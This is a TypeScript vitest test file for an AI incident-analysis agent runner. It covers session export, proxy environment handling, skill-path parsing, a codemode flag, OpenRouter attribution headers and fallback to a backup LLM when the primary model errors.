            type: "entry_appended",
            entry: { type: "compaction", summary: "s", firstKeptEntryId: "e1", tokensBefore: 9000, usage: { totalTokens: 999, cost: { total: 1 } } },
          });
          sub({ type: "entry_appended", entry: { type: "label", targetId: "e1", label: "x" } });
          sub({ type: "entry_appended", entry: { type: "message", message: { role: "user", content: "hi" } } });
        }
      });

      const result = await runner.execute(makeExecuteParams());

      expect(result.tokens_used).toBe(40_501);
      expect(result.cache_read_tokens).toBe(40_400);
      expect(result.cost_usd).toBeCloseTo(0.022, 6);
    });
  });

  // -----------------------------------------------------------------------
  // Session export
  // -----------------------------------------------------------------------

  describe("session export", () => {
    it("should export session JSONL to workDir/session_export.jsonl on success", async () => {
      const fs = await import("node:fs");
      const path = await import("node:path");
      const tmpDir = fs.mkdtempSync(path.join("/tmp", "agent-export-"));

      // Create a fake session file that getSessionFile will point to
      const fakeSessionFile = path.join(tmpDir, "session.jsonl");
      fs.writeFileSync(fakeSessionFile, '{"type":"header","id":"h1"}\n{"type":"message","role":"user","content":"test"}\n');

      // Make SessionManager.create return a mock with getSessionFile pointing to fake file
      const { SessionManager } = await import("@earendil-works/pi-coding-agent");
      (SessionManager.create as any).mockReturnValueOnce({
        newSession: vi.fn(),
        getSessionId: vi.fn(() => "mock-session-123"),
        getSessionFile: vi.fn(() => fakeSessionFile),
      });

      const result = await runner.execute(makeExecuteParams({ workDir: tmpDir }));

      const expectedExportPath = path.join(tmpDir, "session_export.jsonl");
      expect(result.session_export).toBe(expectedExportPath);
      expect(fs.existsSync(expectedExportPath)).toBe(true);

      const exportedContent = fs.readFileSync(expectedExportPath, "utf-8");
      expect(exportedContent).toContain('"type":"header"');
      expect(exportedContent).toContain('"type":"message"');

      // Cleanup
      fs.rmSync(tmpDir, { recursive: true });
    });

    it("should export session JSONL even on execution error", async () => {
      const fs = await import("node:fs");
      const path = await import("node:path");
      const tmpDir = fs.mkdtempSync(path.join("/tmp", "agent-export-err-"));

      const fakeSessionFile = path.join(tmpDir, "session.jsonl");
      fs.writeFileSync(fakeSessionFile, '{"type":"header","id":"h1"}\n');

      const { SessionManager } = await import("@earendil-works/pi-coding-agent");
      (SessionManager.create as any).mockReturnValueOnce({
        newSession: vi.fn(),
        getSessionId: vi.fn(() => "mock-session-123"),
        getSessionFile: vi.fn(() => fakeSessionFile),
      });

      mockSession.prompt.mockRejectedValueOnce(new Error("API error"));

      const result = await runner.execute(makeExecuteParams({ workDir: tmpDir }));

      expect(result.error).toBe("API error");
      const expectedExportPath = path.join(tmpDir, "session_export.jsonl");
      expect(result.session_export).toBe(expectedExportPath);
      expect(fs.existsSync(expectedExportPath)).toBe(true);

      fs.rmSync(tmpDir, { recursive: true });
    });

    it("should return undefined session_export when no session file exists", async () => {
      const result = await runner.execute(makeExecuteParams());

      // Default mock returns undefined for getSessionFile
      expect(result.session_export).toBeUndefined();
    });

    it("should not fail execution when session export fails", async () => {
      const { SessionManager } = await import("@earendil-works/pi-coding-agent");
      (SessionManager.create as any).mockReturnValueOnce({
        newSession: vi.fn(),
        getSessionId: vi.fn(() => "mock-session-123"),
        // Point to a non-existent file — copyFileSync will throw
        getSessionFile: vi.fn(() => "/nonexistent/path/session.jsonl"),
      });

      const result = await runner.execute(makeExecuteParams());

      // Execution should still succeed
      expect(result.session_id).toBe("mock-session-123");
      expect(result.response).toBe("Analysis complete.");
      expect(result.session_export).toBeUndefined();
      expect(result.error).toBeUndefined();
    });
  });

  // -----------------------------------------------------------------------
  // Proxy configuration
  // -----------------------------------------------------------------------

  describe("proxy configuration", () => {
    it("should set env vars and undici EnvHttpProxyAgent when llm_enabled is true", async () => {
      const proxyConfig: ProxyConfig = {
        url: "http://proxy.example.com:8080",
        no_proxy: "localhost,127.0.0.1",
        llm_enabled: true,
        slack_enabled: false,
        zabbix_enabled: false,
        victoria_metrics_enabled: false,
      };

      let capturedHttpProxy: string | undefined;
      let capturedHttpsProxy: string | undefined;
      let capturedNoProxy: string | undefined;
      let capturedDispatcher: string | undefined;

      // Capture env vars and dispatcher during session creation
      const { createAgentSession } = await import("@earendil-works/pi-coding-agent");
      (createAgentSession as any).mockImplementationOnce(async () => {
        capturedHttpProxy = process.env.HTTP_PROXY;
        capturedHttpsProxy = process.env.HTTPS_PROXY;
        capturedNoProxy = process.env.NO_PROXY;
        const undici = await import("undici");
        capturedDispatcher = undici.getGlobalDispatcher()?.constructor?.name;
        return { session: mockSession, extensionsResult: {} };
      });

      await runner.execute(makeExecuteParams({ proxyConfig }));

      expect(capturedHttpProxy).toBe("http://proxy.example.com:8080");
      expect(capturedHttpsProxy).toBe("http://proxy.example.com:8080");
      expect(capturedNoProxy).toBe("localhost,127.0.0.1");
      expect(capturedDispatcher).toBe("EnvHttpProxyAgent");
    });

    it("should NOT set proxy when llm_enabled is false", async () => {
      const proxyConfig: ProxyConfig = {
        url: "http://proxy.example.com:8080",
        no_proxy: "",
        llm_enabled: false,
        slack_enabled: true,
        zabbix_enabled: true,
        victoria_metrics_enabled: false,
      };

      let capturedHttpProxy: string | undefined;
      let capturedDispatcher: string | undefined;

      const { createAgentSession } = await import("@earendil-works/pi-coding-agent");
      (createAgentSession as any).mockImplementationOnce(async () => {
        capturedHttpProxy = process.env.HTTP_PROXY;
        const undici = await import("undici");
        capturedDispatcher = undici.getGlobalDispatcher()?.constructor?.name;
        return { session: mockSession, extensionsResult: {} };
      });

      await runner.execute(makeExecuteParams({ proxyConfig }));

      expect(capturedHttpProxy).toBe("");
      expect(capturedDispatcher).toBe("Agent");
    });

    it("should restore container env (empty in test) and reset dispatcher when no proxy config provided", async () => {
      // Set some stale proxy vars first
      process.env.HTTP_PROXY = "http://old-proxy:1234";
      process.env.HTTPS_PROXY = "http://old-proxy:1234";

      let capturedHttpProxy: string | undefined;
      let capturedDispatcher: string | undefined;

      const { createAgentSession } = await import("@earendil-works/pi-coding-agent");
      (createAgentSession as any).mockImplementationOnce(async () => {
        capturedHttpProxy = process.env.HTTP_PROXY;
        const undici = await import("undici");
        capturedDispatcher = undici.getGlobalDispatcher()?.constructor?.name;
        return { session: mockSession, extensionsResult: {} };
      });

      await runner.execute(makeExecuteParams({ proxyConfig: undefined }));

      // proxy.ts snapshots HTTP_PROXY at module load. In the test process the
      // env is unset at load time, so the snapshot is "" and applyProxyConfig
      // restores that here — i.e. the stale value set above is discarded.
      expect(capturedHttpProxy).toBe("");
      expect(capturedDispatcher).toBe("Agent");
    });

    it("should sync both upper- and lower-case env vars so undici sees a consistent value", async () => {
      // Regression: undici's EnvHttpProxyAgent uses `??` (not `||`) when
      // reading env, so a lowercase empty string would silently shadow a
      // populated uppercase env var. proxy.ts must keep both case variants in
      // lock-step on every applyProxyConfig call.
      const proxyConfig: ProxyConfig = {
        url: "http://proxy.example.com:8080",
        no_proxy: "localhost,127.0.0.1",
        llm_enabled: true,
        slack_enabled: false,
        zabbix_enabled: false,
        victoria_metrics_enabled: false,
      };

      // Simulate the compose-injected lowercase empty defaults before the run
      process.env.http_proxy = "";
      process.env.https_proxy = "";
      process.env.no_proxy = "";

      const captured: Record<string, string | undefined> = {};
      const { createAgentSession } = await import("@earendil-works/pi-coding-agent");
      (createAgentSession as any).mockImplementationOnce(async () => {
        captured.HTTP_PROXY = process.env.HTTP_PROXY;
        captured.HTTPS_PROXY = process.env.HTTPS_PROXY;
        captured.NO_PROXY = process.env.NO_PROXY;
        captured.http_proxy = process.env.http_proxy;
        captured.https_proxy = process.env.https_proxy;
        captured.no_proxy = process.env.no_proxy;
        return { session: mockSession, extensionsResult: {} };
      });

      await runner.execute(makeExecuteParams({ proxyConfig }));

      expect(captured.HTTP_PROXY).toBe("http://proxy.example.com:8080");
      expect(captured.http_proxy).toBe("http://proxy.example.com:8080");
      expect(captured.HTTPS_PROXY).toBe("http://proxy.example.com:8080");
      expect(captured.https_proxy).toBe("http://proxy.example.com:8080");
      expect(captured.NO_PROXY).toBe("localhost,127.0.0.1");
      expect(captured.no_proxy).toBe("localhost,127.0.0.1");
    });

  });
});

// ---------------------------------------------------------------------------
// extractSkillNameFromReadPath — last-skill tracking for formatting rules
// ---------------------------------------------------------------------------

describe("extractSkillNameFromReadPath", () => {
  const skillsDir = "/akmatori/skills";

  it("extracts the skill name from a SKILL.md read", () => {
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills/victoria-metrics/SKILL.md")).toBe(
      "victoria-metrics",
    );
  });

  it("normalizes redundant path segments", () => {
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills/./netbox//SKILL.md")).toBe("netbox");
  });

  it("ignores non-SKILL.md reads inside the skills dir", () => {
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills/netbox/scripts/query.sh")).toBeUndefined();
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills/netbox/README.md")).toBeUndefined();
  });

  it("ignores nested SKILL.md deeper than one level", () => {
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills/a/b/SKILL.md")).toBeUndefined();
  });

  it("ignores SKILL.md outside the skills dir", () => {
    expect(extractSkillNameFromReadPath(skillsDir, "/other/place/netbox/SKILL.md")).toBeUndefined();
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills-evil/netbox/SKILL.md")).toBeUndefined();
  });

  it("ignores a direct read of the skills dir itself", () => {
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills/SKILL.md")).toBeUndefined();
  });

  it("ignores the generated connected-tools skill so the domain skill stays latched", () => {
    expect(extractSkillNameFromReadPath(skillsDir, "/akmatori/skills/connected-tools/SKILL.md")).toBeUndefined();
  });

  it("handles missing skillsDir and non-string args", () => {
    expect(extractSkillNameFromReadPath(undefined, "/akmatori/skills/netbox/SKILL.md")).toBeUndefined();
    expect(extractSkillNameFromReadPath(skillsDir, undefined)).toBeUndefined();
    expect(extractSkillNameFromReadPath(skillsDir, 42)).toBeUndefined();
    expect(extractSkillNameFromReadPath(skillsDir, "")).toBeUndefined();
  });
});

describe("codemode spike flag", () => {
  beforeEach(() => {
    createAgentSessionCalls = [];
  });

  it("is off by default: no gateway_fetch, no codemode extension, no defaultTools", async () => {
    const { DefaultResourceLoader, SettingsManager } = await import("@earendil-works/pi-coding-agent");
    const runner = new AgentRunner({ mcpGatewayUrl: "http://mcp-gateway:8080" });
    await runner.execute(makeExecuteParams({ incidentId: "inc-cm-off" }));

    const opts = createAgentSessionCalls[0];
    const names = opts.customTools.map((t: any) => t.name);
    expect(names).not.toContain("gateway_fetch");
    const loaderArgs = (DefaultResourceLoader as any).mock.calls.at(-1)[0];
    // Only the always-on tool output limit and secret masking.
    expect(loaderArgs.extensionFactories).toHaveLength(2);
    const settingsArgs = (SettingsManager.inMemory as any).mock.calls.at(-1)[0];
    expect(settingsArgs.defaultTools).toBeUndefined();
    const gatewayCall = opts.customTools.find((t: any) => t.name === "gateway_call");
    expect(gatewayCall.promptGuidelines.join("\n")).not.toContain("codemode");
  });

  it("when on: adds gateway_fetch (codemode exposure), the codemode extension and +codemode default tool", async () => {
    const { DefaultResourceLoader, SettingsManager, createCodemodeExtension } = await import("@earendil-works/pi-coding-agent");
    const runner = new AgentRunner({ mcpGatewayUrl: "http://mcp-gateway:8080", codemode: true });
    await runner.execute(makeExecuteParams({ incidentId: "inc-cm-on" }));

    const opts = createAgentSessionCalls[0];
    const fetchTool = opts.customTools.find((t: any) => t.name === "gateway_fetch");
    expect(fetchTool).toBeDefined();
    expect(fetchTool.exposure).toBe("codemode");
    expect(fetchTool.namespace?.name).toBe("akmatori");
    expect(opts.customTools).toHaveLength(7);
    expect(createCodemodeExtension).toHaveBeenCalledWith({ mode: "on", models: false });
    const loaderArgs = (DefaultResourceLoader as any).mock.calls.at(-1)[0];
    expect(loaderArgs.extensionFactories).toHaveLength(3);
    expect(loaderArgs.extensionFactories[2]).toEqual({ __codemodeFactory: true, opts: { mode: "on", models: false } });
    const settingsArgs = (SettingsManager.inMemory as any).mock.calls.at(-1)[0];
    expect(settingsArgs.defaultTools).toEqual(["+codemode"]);
    const gatewayCall = opts.customTools.find((t: any) => t.name === "gateway_call");
    expect(gatewayCall.promptGuidelines.join("\n")).toContain("tools.gateway_fetch");
  });
});

describe("resolveModel OpenRouter attribution", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
  });

  it("adds Akmatori attribution headers to built-in OpenRouter models", () => {
    // Both APIs OpenRouter built-ins use: openai-completions and anthropic-messages.
    for (const id of ["openai/gpt-5.5", "anthropic/claude-fable-5"]) {
      const model = resolveModel("openrouter", id);
      expect(model.headers).toEqual(OPENROUTER_ATTRIBUTION_HEADERS);
    }
  });

  it("adds them to synthesized OpenRouter specs", () => {
    const model = resolveModel("openrouter", "vendor/not-in-catalog-9");
    expect(model.headers?.["HTTP-Referer"]).toBe("https://akmatori.com");
    expect(model.headers?.["X-OpenRouter-Title"]).toBe("Akmatori");
  });

  it("adds them when a custom provider points at openrouter.ai", () => {
    const model = resolveModel("custom", "openai/gpt-5.5", "https://openrouter.ai/api/v1");
    expect(model.headers).toEqual(OPENROUTER_ATTRIBUTION_HEADERS);
  });

  it("sends no attribution headers to other providers", () => {
    expect(resolveModel("anthropic", "claude-sonnet-5").headers).toBeUndefined();
    expect(resolveModel("custom", "m", "https://llm.internal/v1").headers).toBeUndefined();
  });

  it("is turned off by AKMATORI_OPENROUTER_ATTRIBUTION=0", () => {
    vi.stubEnv("AKMATORI_OPENROUTER_ATTRIBUTION", "0");
    expect(resolveModel("openrouter", "openai/gpt-5.5").headers).toBeUndefined();
  });

  it("parses the opt-out value", () => {
    expect(openRouterAttributionEnabled(undefined)).toBe(true);
    expect(openRouterAttributionEnabled("")).toBe(true);
    expect(openRouterAttributionEnabled("1")).toBe(true);
    for (const off of ["0", "false", "FALSE", " no ", "off"]) {
      expect(openRouterAttributionEnabled(off)).toBe(false);
    }
  });
});

// ---------------------------------------------------------------------------
// Fallback LLM (issue #105)
// ---------------------------------------------------------------------------

describe("AgentRunner fallback LLM", () => {
  let runner: AgentRunner;
  const fallback = makeLLMSettings({
    provider: "openrouter",
    model: "openai/gpt-5.5",
    api_key: "sk-or-fallback",
    name: "OpenRouter backup",
  });
  const primary = makeLLMSettings({
    provider: "custom",
    model: "deepseek-v4.1-flash",
    base_url: "https://llm.internal/v1",
    name: "On-prem DeepSeek",
  });

  /** prompt() implementation that ends the turn with a provider error. */
  function failingPrompt(errorMessage: string) {
    return async () => {
      mockSession._emitEvent({
        type: "turn_end",
        message: { role: "assistant", stopReason: "error", errorMessage, usage: { totalTokens: 0 } },
        toolResults: [],
      });
    };
  }

  beforeEach(async () => {
    vi.clearAllMocks();
    mockSession = createMockSession();
    createAgentSessionCalls = [];
    registeredProviders = [];
    runner = new AgentRunner({ mcpGatewayUrl: "http://mcp-gateway:8080" });
    const { primaryBreaker } = await import("../src/llm-fallback.js");
    primaryBreaker.reset();
  });

  it("keeps the single-attempt behaviour when no fallback is set", async () => {
    mockSession.prompt.mockImplementationOnce(failingPrompt("500 status code (no body)"));
    const result = await runner.execute(makeExecuteParams({ llmSettings: primary }));
    expect(result.error).toBe("500 status code (no body)");
    expect(createAgentSessionCalls).toHaveLength(1);
    expect(result.llm_fallback_from).toBeUndefined();
    expect(result.llm_model).toBe("deepseek-v4.1-flash");
  });

  // pi 1.9.0 no longer flags this OpenRouter empty stop; the run must not
  // end as a silent success, and the fallback answers.
  it("treats an empty stop with a failure native reason as a fallback-eligible error", async () => {
    mockSession.prompt.mockImplementationOnce(async () => {
      mockSession._emitEvent({
        type: "turn_end",
        message: {
          role: "assistant",
          content: [{ type: "thinking", thinking: "Let me check" }],
          stopReason: "stop",
          rawStopReason: "stop.insufficient_system_resource",
          usage: { totalTokens: 0 },
        },
        toolResults: [],
      });
    });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(createAgentSessionCalls).toHaveLength(2);
    expect(result.llm_fallback_reason).toBe(
      "OpenRouter returned an empty response (native_finish_reason: insufficient_system_resource)",
    );
  });

  it("uses the fallback when the Codex primary has no usable sign-in", async () => {
    // The mocked runtime resolves no auth for openai-codex: no stored sign-in.
    const codex = makeLLMSettings({ provider: "openai-codex", model: "gpt-6.1-sol", api_key: "" });
    const onOutput = vi.fn();
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: codex, fallbackLlmSettings: fallback, onOutput }),
    );

    expect(result.error).toBeUndefined();
    // The primary failed before its session existed; only the fallback ran.
    expect(createAgentSessionCalls).toHaveLength(1);
    expect(createAgentSessionCalls[0].model.id).toBe("openai/gpt-5.5");
    expect(result.llm_fallback_from).toBe("openai-codex/gpt-6.1-sol");
    expect(result.llm_fallback_reason).toContain("Connect ChatGPT");
    expect(onOutput.mock.calls.map((c) => c[0]).join("")).toContain("switched to fallback");
    expect(result.full_log).toContain("switched to fallback");
  });

  it("runs Codex agent sessions over SSE", async () => {
    const { ModelRuntime, SettingsManager } = await import("@earendil-works/pi-coding-agent");
    (ModelRuntime.create as any).mockImplementationOnce(async () => ({
      getAuth: vi.fn(async () => ({ auth: { apiKey: "codex-token" } })),
    }));
    const codex = makeLLMSettings({ provider: "openai-codex", model: "gpt-6.1-sol", api_key: "" });
    const result = await runner.execute(makeExecuteParams({ llmSettings: codex }));

    expect(result.error).toBeUndefined();
    expect((SettingsManager as any).inMemory).toHaveBeenLastCalledWith(
      expect.objectContaining({ transport: "sse" }),
    );
  });

  it("runs again on the fallback after a 5xx and reports the fallback model", async () => {
    mockSession.prompt.mockImplementationOnce(failingPrompt("500 status code (no body)"));
    const onOutput = vi.fn();
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback, onOutput }),
    );

    expect(result.error).toBeUndefined();
    expect(result.response).toBe("Analysis complete.");
    expect(createAgentSessionCalls).toHaveLength(2);
    expect(createAgentSessionCalls[1].model.id).toBe("openai/gpt-5.5");
    expect(result.llm_provider).toBe("openrouter");
    expect(result.llm_model).toBe("openai/gpt-5.5");
    expect(result.llm_fallback_from).toBe("custom/deepseek-v4.1-flash");
    expect(result.llm_fallback_reason).toBe("500 status code (no body)");
    const notice = onOutput.mock.calls.map((c) => c[0]).join("");
    expect(notice).toContain("Primary LLM On-prem DeepSeek (custom/deepseek-v4.1-flash) failed (500 status code (no body))");
    expect(notice).toContain("switched to fallback OpenRouter backup (openrouter/openai/gpt-5.5)");
    expect(result.full_log).toContain("switched to fallback");
  });

  it("falls back on resume too", async () => {
    mockSession.prompt.mockImplementationOnce(failingPrompt("Connection error: connect ECONNREFUSED"));
    const result = await runner.resume(
      makeResumeParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBeUndefined();
    expect(result.llm_fallback_from).toBe("custom/deepseek-v4.1-flash");
  });

  it("does not fall back on a non-transient error (bad key, context overflow)", async () => {
    for (const err of [
      "401 Incorrect API key provided",
      "400 This model's maximum context length is 128000 tokens",
    ]) {
      createAgentSessionCalls = [];
      mockSession.prompt.mockImplementationOnce(failingPrompt(err));
      const result = await runner.execute(
        makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
      );
      expect(result.error).toBe(err);
      expect(createAgentSessionCalls).toHaveLength(1);
      expect(result.llm_fallback_from).toBeUndefined();
    }
  });

  it("returns the fallback's error when both fail", async () => {
    mockSession.prompt
      .mockImplementationOnce(failingPrompt("503 Service Unavailable"))
      .mockImplementationOnce(failingPrompt("502 Bad Gateway"));
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBe("502 Bad Gateway");
    expect(result.llm_model).toBe("openai/gpt-5.5");
    expect(result.llm_fallback_from).toBe("custom/deepseek-v4.1-flash");
  });

  it("does not start a fallback attempt for a cancelled run", async () => {
    mockSession.prompt.mockImplementationOnce(async () => {
      await runner.cancel("inc-001");
      await failingPrompt("500 status code (no body)")();
    });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBe("500 status code (no body)");
    expect(createAgentSessionCalls).toHaveLength(1);
  });

  /** prompt() implementation that runs a side-effect tool, then fails. */
  function failingAfterTool(errorMessage: string) {
    return async () => {
      mockSession._emitEvent({ type: "tool_execution_start", toolCallId: "t0", toolName: "read", args: { path: "/x" } });
      mockSession._emitEvent({ type: "tool_execution_start", toolCallId: "t1", toolName: "gateway_call", args: {} });
      mockSession._emitEvent({
        type: "turn_end",
        message: { role: "assistant", stopReason: "toolUse", usage: { totalTokens: 100, input: 80, output: 20 } },
        toolResults: [],
      });
      await failingPrompt(errorMessage)();
    };
  }

  it("continues in the same session on the fallback after a side-effect tool", async () => {
    const { primaryBreaker, llmKey } = await import("../src/llm-fallback.js");
    let failuresAtContinue = -1;
    const answer = mockSession.prompt.getMockImplementation()!;
    mockSession.prompt
      .mockImplementationOnce(failingAfterTool("500 status code (no body)"))
      .mockImplementationOnce(async (text) => {
        failuresAtContinue = primaryBreaker.failures(llmKey(primary));
        await answer(text);
      });
    const onOutput = vi.fn();
    const result = await runner.execute(
      makeExecuteParams({
        llmSettings: primary,
        fallbackLlmSettings: { ...fallback, thinking_level: "high" },
        onOutput,
      }),
    );

    expect(result.error).toBeUndefined();
    expect(result.response).toBe("Analysis complete.");
    expect(createAgentSessionCalls).toHaveLength(1);
    expect(mockSession.setModel.mock.calls.map(([m]) => m.id)).toEqual(["openai/gpt-5.5"]);
    expect(mockSession.setThinkingLevel).toHaveBeenCalledWith("high");
    expect(mockSession.prompt).toHaveBeenCalledTimes(2);
    expect(mockSession.prompt.mock.calls[1][0]).toContain("Continue the task from where it stopped");
    expect(result.llm_model).toBe("openai/gpt-5.5");
    expect(result.llm_fallback_from).toBe("custom/deepseek-v4.1-flash");
    expect(result.llm_fallback_reason).toBe("500 status code (no body)");
    expect(onOutput.mock.calls.map((c) => c[0]).join("")).toContain("switched to fallback");
    expect(result.full_log).toContain("switched to fallback");
    // One subscription counts both parts of the run, each once.
    expect(result.tokens_used).toBe(1600);
    expect(result.input_tokens).toBe(1080);
    // The breaker learned of the failure when it happened, and only once.
    expect(failuresAtContinue).toBe(1);
    expect(primaryBreaker.failures(llmKey(primary))).toBe(1);
  });

  it("does not report the primary's partial text as the answer of an empty fallback turn", async () => {
    mockSession.prompt
      .mockImplementationOnce(async () => {
        mockSession._emitEvent({
          type: "message_update",
          message: {},
          assistantMessageEvent: { type: "text_delta", contentIndex: 0, delta: "The root cause is", partial: {} },
        });
        await failingAfterTool("500 status code (no body)")();
      })
      .mockImplementationOnce(async () => {
        const message = {
          role: "assistant",
          stopReason: "stop",
          content: [{ type: "thinking", thinking: "Nothing to add." }],
          usage: { totalTokens: 50 },
        };
        mockSession.messages.push(message);
        mockSession._emitEvent({ type: "turn_end", message, toolResults: [] });
      });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBeUndefined();
    expect(result.llm_model).toBe("openai/gpt-5.5");
    expect(result.response).toBe("");
    // The log and the totals still cover both parts of the run.
    expect(result.full_log).toContain("The root cause is");
    expect(result.tokens_used).toBe(150);
  });

  it("does not continue after a side-effect tool when no fallback is set", async () => {
    mockSession.prompt.mockImplementationOnce(failingAfterTool("500 status code (no body)"));
    const result = await runner.execute(makeExecuteParams({ llmSettings: primary }));
    expect(result.error).toBe("500 status code (no body)");
    expect(mockSession.prompt).toHaveBeenCalledTimes(1);
    expect(mockSession.setModel).not.toHaveBeenCalled();
  });

  it("does not continue after a side-effect tool on a non-transient error", async () => {
    mockSession.prompt.mockImplementationOnce(failingAfterTool("401 Incorrect API key provided"));
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBe("401 Incorrect API key provided");
    expect(mockSession.prompt).toHaveBeenCalledTimes(1);
    expect(result.llm_fallback_from).toBeUndefined();
  });

  it("keeps the no-replay error when the switch itself fails", async () => {
    const { primaryBreaker, llmKey } = await import("../src/llm-fallback.js");
    mockSession.prompt.mockImplementationOnce(failingAfterTool("500 status code (no body)"));
    mockSession.setModel.mockRejectedValueOnce(new Error("No API key for openrouter/openai/gpt-5.5"));
    const onOutput = vi.fn();
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback, onOutput }),
    );
    expect(result.error).toBe("500 status code (no body)");
    expect(createAgentSessionCalls).toHaveLength(1);
    expect(mockSession.prompt).toHaveBeenCalledTimes(1);
    expect(result.llm_model).toBe("deepseek-v4.1-flash");
    expect(result.llm_fallback_from).toBeUndefined();
    const output = onOutput.mock.calls.map((c) => c[0]).join("");
    expect(output).toContain("after 1 tool call(s)");
    expect(output).not.toContain("switched to fallback");
    expect(primaryBreaker.failures(llmKey(primary))).toBe(1);
  });

  it("does not continue a run that was cancelled during the switch", async () => {
    mockSession.prompt.mockImplementationOnce(failingAfterTool("500 status code (no body)"));
    mockSession.setModel.mockImplementationOnce(async () => {
      expect(runner.hasActiveSession("inc-001")).toBe(true);
      await runner.cancel("inc-001");
    });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(mockSession.setModel).toHaveBeenCalledTimes(1);
    expect(mockSession.prompt).toHaveBeenCalledTimes(1);
    expect(result.error).toBe("500 status code (no body)");
    expect(result.llm_fallback_from).toBeUndefined();
    expect(runner.hasActiveSession("inc-001")).toBe(false);
  });

  it("does not continue a run when the runner is disposed during the switch", async () => {
    let releaseAbort!: () => void;
    let disposing: Promise<void> | undefined;
    mockSession.prompt.mockImplementationOnce(failingAfterTool("500 status code (no body)"));
    mockSession.setModel.mockImplementationOnce(async () => {
      // dispose() still waits for a session to unwind while this run goes on.
      mockSession.abort.mockImplementationOnce(() => new Promise<void>((resolve) => (releaseAbort = resolve)));
      disposing = runner.dispose();
    });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    releaseAbort();
    await disposing;
    expect(mockSession.prompt).toHaveBeenCalledTimes(1);
    expect(createAgentSessionCalls).toHaveLength(1);
    expect(result.error).toBe("500 status code (no body)");
    expect(result.llm_fallback_from).toBeUndefined();
  });

  it("aborts the compaction before the continue prompt when the run was cancelled in preflight", async () => {
    mockSession.prompt
      .mockImplementationOnce(failingAfterTool("500 status code (no body)"))
      .mockImplementationOnce(async () => {
        await runner.cancel("inc-001"); // pi ignores this abort: no active run yet
        mockSession.abort.mockClear();
        mockSession._emitEvent({ type: "compaction_start", reason: "threshold" });
      });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(mockSession.abort).toHaveBeenCalledTimes(1);
    expect(result.error).toBe("500 status code (no body)");
  });

  it("reports the fallback's error when the continued run fails too", async () => {
    mockSession.prompt
      .mockImplementationOnce(failingAfterTool("503 Service Unavailable"))
      .mockImplementationOnce(failingPrompt("502 Bad Gateway"));
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBe("502 Bad Gateway");
    expect(mockSession.prompt).toHaveBeenCalledTimes(2);
    expect(result.llm_model).toBe("openai/gpt-5.5");
    expect(result.llm_fallback_from).toBe("custom/deepseek-v4.1-flash");
  });

  it("replaces the primary's sampling settings with the fallback's", async () => {
    const upstream = vi.fn(async (payload: any) => ({ ...payload, fromExtension: true }));
    mockSession.agent.onPayload = upstream;
    const model = { api: "openai-completions", provider: "openrouter" };
    const payloads: any[] = [];
    mockSession.prompt
      .mockImplementationOnce(async () => {
        payloads.push(await mockSession.agent.onPayload!({}, model));
        await failingAfterTool("500 status code (no body)")();
      })
      .mockImplementationOnce(async () => {
        payloads.push(await mockSession.agent.onPayload!({}, model));
      });
    await runner.execute(
      makeExecuteParams({
        llmSettings: { ...primary, temperature: 0.1, top_p: 0.5 },
        fallbackLlmSettings: { ...fallback, temperature: 0.9 },
      }),
    );
    expect(payloads).toEqual([
      { temperature: 0.1, top_p: 0.5, fromExtension: true },
      { temperature: 0.9, fromExtension: true },
    ]);
  });

  it("still falls back when the primary only read files", async () => {
    mockSession.prompt.mockImplementationOnce(async () => {
      mockSession._emitEvent({ type: "tool_execution_start", toolCallId: "t0", toolName: "read", args: { path: "/x" } });
      await failingPrompt("503 Service Unavailable")();
    });
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(result.error).toBeUndefined();
    expect(result.llm_fallback_from).toBe("custom/deepseek-v4.1-flash");
  });

  it("keeps the scope busy between the attempts and honours a cancel during fallback bootstrap", async () => {
    const { createAgentSession } = await import("@earendil-works/pi-coding-agent");
    mockSession.prompt.mockImplementationOnce(failingPrompt("500 status code (no body)"));
    let busyDuringBootstrap: boolean | undefined;
    (createAgentSession as any)
      .mockImplementationOnce(async (opts: any) => {
        createAgentSessionCalls.push(opts);
        return { session: mockSession, extensionsResult: {} };
      })
      .mockImplementationOnce(async (opts: any) => {
        createAgentSessionCalls.push(opts);
        // A cancel arrives while the fallback session is being created.
        busyDuringBootstrap = runner.hasActiveSession("inc-001");
        await runner.cancel("inc-001");
        return { session: mockSession, extensionsResult: {} };
      });
    const promptCalls = mockSession.prompt.mock.calls.length;
    const result = await runner.execute(
      makeExecuteParams({ llmSettings: primary, fallbackLlmSettings: fallback }),
    );
    expect(busyDuringBootstrap).toBe(true);
    expect(createAgentSessionCalls).toHaveLength(2);
    // Only the primary attempt prompted; the cancelled fallback never did.
    expect(mockSession.prompt.mock.calls.length).toBe(promptCalls + 1);
    expect(result.error).toBe("Execution cancelled");
    expect(runner.hasActiveSession("inc-001")).toBe(false);
  });

